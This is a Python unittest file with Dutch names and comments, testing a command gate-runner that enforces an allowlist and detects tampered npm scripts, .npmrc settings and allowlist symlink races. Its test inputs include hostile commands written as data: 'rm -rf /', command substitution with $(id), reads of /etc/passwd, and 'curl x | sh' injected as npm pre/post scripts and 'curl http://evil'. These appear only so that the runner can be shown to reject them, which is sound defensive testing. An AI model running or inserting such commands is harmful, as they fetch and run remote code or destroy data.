"""Tests voor gate-runner in een tijdelijke repo onder b7-test/ (geen dotnet of npm nodig).
Draaien: python3 -I test_gate_runner.py"""
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest

HIER = os.path.dirname(os.path.abspath(__file__))
SCRIPT = os.path.join(HIER, "gate-runner.py")
BASIS = "/tmp/claude-1000/s/316619842134/scratchpad/b7-test"
ENV = dict(os.environ, GIT_CONFIG_GLOBAL="/dev/null", GIT_CONFIG_NOSYSTEM="1",
           GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@t", GIT_COMMITTER_NAME="t", GIT_COMMITTER_EMAIL="t@t")


WRAPPER = ("import importlib.util, sys; "
           "s = importlib.util.spec_from_file_location('gr', sys.argv[1]); m = importlib.util.module_from_spec(s); "
           "s.loader.exec_module(m); d = sys.argv[2]; m.devloop_map = lambda: d; sys.argv = ['gate-runner'] + sys.argv[3:]; m.main()")


def laad_module():
    import importlib.util
    s = importlib.util.spec_from_file_location("gr", SCRIPT)
    m = importlib.util.module_from_spec(s)
    s.loader.exec_module(m)
    return m


def git(cwd, *a):
    return subprocess.run(["git", *a], cwd=cwd, env=ENV, check=True, capture_output=True, text=True).stdout.strip()


def schrijf(pad, tekst):
    with open(pad, "w") as f:
        f.write(tekst)


class T(unittest.TestCase):
    def setUp(self):
        os.makedirs(BASIS, exist_ok=True)
        self.d = tempfile.mkdtemp(dir=BASIS)
        self.wt = os.path.join(self.d, "wt")
        os.makedirs(self.wt)
        git(self.wt, "init", "-q", "-b", "main")
        schrijf(os.path.join(self.wt, "package.json"), json.dumps({"scripts": {"lint": "x", "test": "y"}}))
        git(self.wt, "add", ".")
        git(self.wt, "commit", "-qm", "basis")
        self.basis = git(self.wt, "rev-parse", "HEAD")
        schrijf(os.path.join(self.wt, "ok.py"), "print('ok')\n")
        schrijf(os.path.join(self.wt, "rood.py"), "import sys; print('stuk'); sys.exit(3)\n")
        schrijf(os.path.join(self.wt, "traag.py"), "import time; time.sleep(30)\n")
        schrijf(os.path.join(self.wt, "env.py"), "import os; print('TOKEN=' + os.environ.get('GH_TOKEN', 'afwezig'))\n")
        schrijf(os.path.join(self.wt, "geen.py"), "print('No test is available in x')\n")
        # eigen HOME per test: de allowlist staat in <HOME>/.config/devloop, nooit in de echte home
        self.home = os.path.join(self.d, "home")
        self.map = os.path.join(self.home, ".config", "devloop")
        os.makedirs(self.map)
        self.env = dict(ENV, HOME=self.home)
        self.al = os.path.join(self.map, "allowlist-wt.json")
        schrijf(self.al, json.dumps({"exact": ["python3 -I ok.py", "python3 -I rood.py", "python3 -I traag.py",
                                               "python3 -I env.py", "python3 -I geen.py", "nietbestaand-programma"]}))
        self.log = os.path.join(self.d, "logs")

    def tearDown(self):
        shutil.rmtree(self.d, ignore_errors=True)

    def run_(self, *gates, extra=(), opdracht="run", env=None):
        args = [opdracht, "--worktree", self.wt, "--log-dir", self.log,
                "--allowlist", self.al, "--basis", self.basis, *extra]
        for g in gates:
            args += ["--gate", g]
        r = self.start(args, env)
        return r.returncode, json.loads(r.stdout)

    def start(self, args, env=None):
        """Start gate-runner via een wrapper die de grens op de tijdelijke map zet (niet via env of argv van het script)."""
        return subprocess.run([sys.executable, "-I", "-c", WRAPPER, SCRIPT, self.map, *args],
                              env=env or self.env, capture_output=True, text=True)

    def test_groen(self):
        rc, o = self.run_("build=python3 -I ok.py")
        self.assertEqual((rc, o["uitkomst"], o["telt_als_herstelronde"]), (0, "groen", False))
        self.assertEqual(o["resultaten"][0]["log_sha256"], __import__("hashlib").sha256(open(o["resultaten"][0]["log"], "rb").read()).hexdigest())

    def test_rood_telt_als_herstelronde(self):
        rc, o = self.run_("build=python3 -I ok.py", "suite=python3 -I rood.py")
        self.assertEqual((rc, o["uitkomst"], o["telt_als_herstelronde"]), (1, "rood", True))
        self.assertEqual([r["uitslag"] for r in o["resultaten"]], ["PASS", "FAIL"])
        self.assertIn("stuk", open(o["resultaten"][1]["log"]).read())

    def test_timeout_is_infrastructuur_geen_herstelronde(self):
        rc, o = self.run_("suite=python3 -I traag.py", extra=("--timeout", "1"))
        self.assertEqual((rc, o["uitkomst"], o["telt_als_herstelronde"]), (3, "infrastructuur", False))

    def test_programma_niet_gevonden_is_infrastructuur(self):
        rc, o = self.run_("lint=nietbestaand-programma")
        self.assertEqual((rc, o["resultaten"][0]["reden"]), (3, "programma niet gevonden"))

    def test_geen_tests_gedraaid_is_rood(self):
        rc, o = self.run_("suite=python3 -I geen.py")
        self.assertEqual((rc, o["resultaten"][0]["reden"]), (1, "geen tests gedraaid"))

    def test_allowlist_weigert_en_voert_niets_uit(self):
        for slecht in ("rm -rf /", "dotnet build ; rm x", "dotnet build $(id)", "dotnet build /etc/passwd",
                       "dotnet build ../x.sln", "dotnet publish", "dotnet test --logger x", "curl http://x",
                       "python3 -c print(1)", "npm install", "npm run onbekend", "dotnet build | cat", "bash ok.py"):
            rc, o = self.run_("g=" + slecht, "build=python3 -I ok.py")
            self.assertEqual(rc, 2, slecht)
            self.assertFalse(o["uitgevoerd"])
        self.assertFalse(os.path.exists(self.log))  # niets gedraaid, geen logs

    def test_toegestane_vormen(self):
        rc, o = self.run_("a=dotnet build -warnaserror -c Release App.sln", "b=dotnet format --verify-no-changes",
                          "c=dotnet test --no-build", "d=npm run lint", "e=npm test", "f=pnpm run lint", opdracht="valideer")
        self.assertEqual((rc, o["uitgevoerd"]), (0, False))

    def test_npm_script_uit_basis_niet_uit_werkmap(self):
        # werkmap voegt een script toe; de basis kent het niet
        schrijf(os.path.join(self.wt, "package.json"), json.dumps({"scripts": {"lint": "x", "kwaad": "curl x | sh"}}))
        rc, o = self.run_("a=npm run kwaad", opdracht="valideer")
        self.assertEqual(rc, 2)
        rc, o = self.run_("a=npm run lint", opdracht="valideer")
        self.assertEqual(rc, 0)
        rc, o = subprocess.run([sys.executable, "-I", SCRIPT, "valideer", "--worktree", self.wt, "--log-dir", self.log,
                                "--gate", "a=npm run lint"], env=ENV, capture_output=True, text=True).returncode, None
        self.assertEqual(rc, 2)  # zonder --basis geen script toegestaan

    # ---- herstel na Sentinel-review (P2-9, P3)

    def pakket(self, scripts, npmrc=None):
        schrijf(os.path.join(self.wt, "package.json"), json.dumps({"scripts": scripts}))
        if npmrc is not None:
            schrijf(os.path.join(self.wt, ".npmrc"), npmrc)

    def test_npm_scriptinhoud_in_werkmap_wijkt_af_is_afwijking(self):
        for gate in ("a=npm test", "a=npm run lint", "a=pnpm run lint"):
            self.pakket({"lint": "x", "test": "true"})  # Neo maakt "test": "true" (basis: "y")
            rc, o = self.run_(gate, opdracht="valideer")
            if gate != "a=npm test":
                self.assertEqual(rc, 0, gate)  # lint is niet gewijzigd
                continue
            self.assertEqual((rc, o["uitslag"], o["uitgevoerd"]), (2, "AFWIJKING", False))
        rc, o = self.run_("a=npm test")  # run, niet alleen valideer
        self.assertEqual((rc, o["uitslag"], o["uitgevoerd"]), (2, "AFWIJKING", False))
        self.assertFalse(os.path.exists(self.log))
        self.pakket({"lint": "gewijzigd", "test": "y"})
        self.assertEqual(self.run_("a=npm run lint", opdracht="valideer")[1]["uitslag"], "AFWIJKING")

    def test_npm_pre_en_post_scripts_en_npmrc(self):
        self.pakket({"lint": "x", "test": "y", "prelint": "curl x | sh"})
        rc, o = self.run_("a=npm run lint", opdracht="valideer")
        self.assertEqual((rc, o["uitslag"]), (2, "AFWIJKING"))
        self.pakket({"lint": "x", "test": "y", "posttest": "curl x | sh"})
        self.assertEqual(self.run_("a=npm test", opdracht="valideer")[1]["uitslag"], "AFWIJKING")
        self.pakket({"lint": "x", "test": "y"}, npmrc="script-shell=/tmp/kwaad.sh\n")
        self.assertEqual(self.run_("a=npm test", opdracht="valideer")[1]["uitslag"], "AFWIJKING")
        os.remove(os.path.join(self.wt, ".npmrc"))
        self.assertEqual(self.run_("a=npm test", opdracht="valideer")[0], 0)  # gelijk aan de basis: toegestaan

    def test_npm_test_zonder_basis_wordt_geweigerd(self):
        r = subprocess.run([sys.executable, "-I", SCRIPT, "valideer", "--worktree", self.wt, "--log-dir", self.log,
                            "--gate", "a=npm test"], env=ENV, capture_output=True, text=True)
        self.assertEqual(r.returncode, 2)

    def test_basis_moet_een_sha_zijn(self):
        for slecht in ("--output=/tmp/x", "-x", "main", "HEAD~1", "abc"):
            r = subprocess.run([sys.executable, "-I", SCRIPT, "valideer", "--worktree", self.wt, "--log-dir", self.log,
                                "--gate", "a=npm test", "--basis=" + slecht], env=ENV, capture_output=True, text=True)
            self.assertEqual(r.returncode, 2, slecht)

    def test_geheimen_niet_in_omgeving(self):
        env = dict(self.env, GH_TOKEN="geheim123")
        rc, o = self.run_("g=python3 -I env.py", env=env)
        self.assertEqual(rc, 0)
        log = open(o["resultaten"][0]["log"]).read()
        self.assertIn("TOKEN=afwezig", log)
        self.assertNotIn("geheim123", log)

    def test_brief(self):
        brief = os.path.join(self.d, "task-brief.md")
        schrijf(brief, "---\ntask_id: T1\ncontrolecommando: dotnet build -warnaserror && dotnet test --no-build\n---\n# Doel\n")
        rc, o = self.run_(extra=("--brief", brief), opdracht="valideer")
        self.assertEqual((rc, o["commandos"]), (0, ["dotnet build -warnaserror", "dotnet test --no-build"]))
        schrijf(brief, "---\ntask_id: T1\ncontrolecommando:\n  - npm run lint\n  - rm -rf x\n---\n")
        self.assertEqual(self.run_(extra=("--brief", brief), opdracht="valideer")[0], 2)

    def test_log_wordt_niet_overschreven(self):
        self.assertEqual(self.run_("build=python3 -I ok.py")[0], 0)
        rc, o = self.run_("build=python3 -I ok.py")
        self.assertEqual(rc, 2)

    # ---- allowlist alleen uit ~/.config/devloop/ met de naam van het project (CHG-213)

    def allowlist_geweigerd(self, pad, opdracht="run", worktree=None):
        args = [opdracht, "--worktree", worktree or self.wt, "--log-dir", self.log,
                "--allowlist", pad, "--basis", self.basis, "--gate", "build=python3 -I ok.py"]
        r = self.start(args)
        o = json.loads(r.stdout)
        self.assertEqual((r.returncode, o["uitslag"]), (2, "GEWEIGERD"), pad)
        self.assertFalse(o["uitgevoerd"])
        self.assertFalse(os.path.exists(self.log))
        return o

    def test_allowlist_buiten_de_map_wordt_geweigerd(self):
        buiten = os.path.join(self.d, "allowlist-wt.json")
        shutil.copy(self.al, buiten)
        self.allowlist_geweigerd(buiten)

    def test_allowlist_symlink_naar_buiten_wordt_geweigerd(self):
        buiten = os.path.join(self.d, "allowlist-wt.json")
        shutil.copy(self.al, buiten)
        os.remove(self.al)
        os.symlink(buiten, self.al)
        self.allowlist_geweigerd(self.al)

    def test_allowlist_met_punt_punt_naar_buiten_wordt_geweigerd(self):
        buiten = os.path.join(self.d, "allowlist-wt.json")
        shutil.copy(self.al, buiten)
        self.allowlist_geweigerd(os.path.join(self.map, "..", "..", "..", "allowlist-wt.json"))

    def test_allowlist_met_verkeerde_projectnaam_wordt_geweigerd(self):
        ander = os.path.join(self.map, "allowlist-ander.json")
        shutil.copy(self.al, ander)
        o = self.allowlist_geweigerd(ander)
        self.assertIn("allowlist-wt.json", o["reden"])

    def test_allowlist_symlink_binnen_de_map_is_toegestaan(self):
        os.makedirs(os.path.join(self.map, "sub"))
        echt = os.path.join(self.map, "sub", "allowlist-wt.json")
        os.rename(self.al, echt)
        os.symlink(echt, self.al)
        self.assertEqual(self.run_("build=python3 -I ok.py")[0], 0)

    def test_allowlist_met_prefix_van_de_map_wordt_geweigerd(self):
        evil = os.path.join(self.home, ".config", "devloop-evil")
        os.makedirs(evil)
        pad = os.path.join(evil, "allowlist-wt.json")
        shutil.copy(self.al, pad)
        self.allowlist_geweigerd(pad)

    def test_allowlist_naam_volgt_het_echte_pad_van_een_worktree_symlink(self):
        link = os.path.join(self.d, "link")
        os.symlink(self.wt, link)
        # de naam van het echte pad ("wt") telt: allowlist-wt.json is toegestaan, allowlist-link.json niet
        r = self.start(["valideer", "--worktree", link, "--log-dir", self.log, "--allowlist", self.al,
                        "--basis", self.basis, "--gate", "a=python3 -I ok.py"])
        self.assertEqual((r.returncode, json.loads(r.stdout)["uitslag"]), (0, "OK"))
        fout = os.path.join(self.map, "allowlist-link.json")
        shutil.copy(self.al, fout)
        self.allowlist_geweigerd(fout, worktree=link)

    def test_geweigerde_allowlist_geldt_ook_bij_valideer(self):
        buiten = os.path.join(self.d, "allowlist-wt.json")
        shutil.copy(self.al, buiten)
        self.allowlist_geweigerd(buiten, opdracht="valideer")

    def test_run_zonder_allowlist_werkt_nog(self):
        args = ["valideer", "--worktree", self.wt, "--log-dir", self.log, "--basis", self.basis,
                "--gate", "b=dotnet build -warnaserror"]
        r = self.start(args)
        self.assertEqual((r.returncode, json.loads(r.stdout)["uitslag"]), (0, "OK"))

    def test_home_in_de_omgeving_verplaatst_de_grens_niet(self):
        # zonder wrapper: de echte grens komt uit pwd, niet uit $HOME
        r = subprocess.run([sys.executable, "-I", SCRIPT, "valideer", "--worktree", self.wt, "--log-dir", self.log,
                            "--allowlist", self.al, "--gate", "a=python3 -I ok.py"],
                           env=self.env, capture_output=True, text=True)
        self.assertEqual((r.returncode, json.loads(r.stdout)["uitslag"]), (2, "GEWEIGERD"))

    def test_grens_komt_uit_de_wachtwoordendatabase(self):
        import pwd
        m = laad_module()
        self.assertEqual(m.devloop_map(), os.path.join(pwd.getpwuid(os.getuid()).pw_dir, ".config", "devloop"))

    def test_allowlist_wordt_gelezen_via_het_gecontroleerde_pad(self):
        # race: na de controle wijst het opgegeven pad naar een andere lijst
        sub = os.path.join(self.map, "sub")
        os.makedirs(sub)
        echt_goed = os.path.join(sub, "allowlist-wt.json")
        os.rename(self.al, echt_goed)
        os.symlink(echt_goed, self.al)
        evil = os.path.join(self.d, "evil.json")
        schrijf(evil, json.dumps({"exact": ["curl http://evil"]}))
        m = laad_module()
        m.devloop_map = lambda: self.map
        echte = m.allowlist_weigering

        def wissel(allowlist, worktree):
            uitkomst = echte(allowlist, worktree)
            os.remove(self.al)
            os.symlink(evil, self.al)
            return uitkomst
        m.allowlist_weigering = wissel
        uitvoer = []
        m.uit = lambda o, c: (uitvoer.append((o, c)), sys.exit(c))
        sys.argv = ["x", "valideer", "--worktree", self.wt, "--log-dir", self.log, "--allowlist", self.al,
                    "--basis", self.basis, "--gate", "a=python3 -I ok.py"]
        with self.assertRaises(SystemExit):
            m.main()
        self.assertEqual((uitvoer[0][0]["uitslag"], uitvoer[0][1]), ("OK", 0))

    def test_laatste_component_wordt_na_de_controle_een_symlink_geeft_fout(self):
        # O_NOFOLLOW: het echte pad zelf wordt na de controle vervangen door een symlink naar buiten
        evil = os.path.join(self.d, "evil.json")
        schrijf(evil, json.dumps({"exact": ["curl http://evil"]}))
        m = laad_module()
        m.devloop_map = lambda: self.map
        echte = m.allowlist_weigering

        def wissel(allowlist, worktree):
            uitkomst = echte(allowlist, worktree)
            os.remove(uitkomst[0])
            os.symlink(evil, uitkomst[0])
            return uitkomst
        m.allowlist_weigering = wissel
        uitvoer = []
        m.uit = lambda o, c: (uitvoer.append((o, c)), sys.exit(c))
        sys.argv = ["x", "valideer", "--worktree", self.wt, "--log-dir", self.log, "--allowlist", self.al,
                    "--basis", self.basis, "--gate", "a=python3 -I ok.py"]
        with self.assertRaises(SystemExit):
            m.main()
        self.assertEqual((uitvoer[0][0]["uitslag"], uitvoer[0][1]), ("FOUT", 2))

    def test_grens_die_zelf_een_symlink_is_wordt_geaccepteerd(self):
        # bv. dotfiles: ~/.config/devloop is een symlink naar een map elders
        link = os.path.join(self.d, "devloop-link")
        os.symlink(self.map, link)
        r = subprocess.run([sys.executable, "-I", "-c", WRAPPER, SCRIPT, link, "valideer", "--worktree", self.wt,
                            "--log-dir", self.log, "--allowlist", os.path.join(link, "allowlist-wt.json"),
                            "--basis", self.basis, "--gate", "a=python3 -I ok.py"],
                           env=self.env, capture_output=True, text=True)
        self.assertEqual((r.returncode, json.loads(r.stdout)["uitslag"]), (0, "OK"))

    def test_ontbrekende_passwd_regel_geeft_fout_exit_2(self):
        import pwd
        m = laad_module()
        uitvoer = []
        m.uit = lambda o, c: (uitvoer.append((o, c)), sys.exit(c))
        origineel = pwd.getpwuid
        pwd.getpwuid = lambda uid: (_ for _ in ()).throw(KeyError(uid))
        sys.argv = ["x", "valideer", "--worktree", self.wt, "--log-dir", self.log, "--allowlist", self.al,
                    "--basis", self.basis, "--gate", "a=python3 -I ok.py"]
        try:
            with self.assertRaises(SystemExit):
                m.main()
        finally:
            pwd.getpwuid = origineel
        self.assertEqual((uitvoer[0][0]["uitslag"], uitvoer[0][1]), ("FOUT", 2))

    def test_allowlist_met_verkeerde_vorm_geeft_fout_exit_2(self):
        for inhoud in ([], ["a"], {"exact": [["niet", "hashbaar"]]}, {"exact": 5}):
            schrijf(self.al, json.dumps(inhoud))
            args = ["valideer", "--worktree", self.wt, "--log-dir", self.log, "--allowlist", self.al,
                    "--basis", self.basis, "--gate", "a=python3 -I ok.py"]
            r = self.start(args)
            self.assertEqual((r.returncode, json.loads(r.stdout)["uitslag"]), (2, "FOUT"), inhoud)


if __name__ == "__main__":
    unittest.main(warnings="ignore")
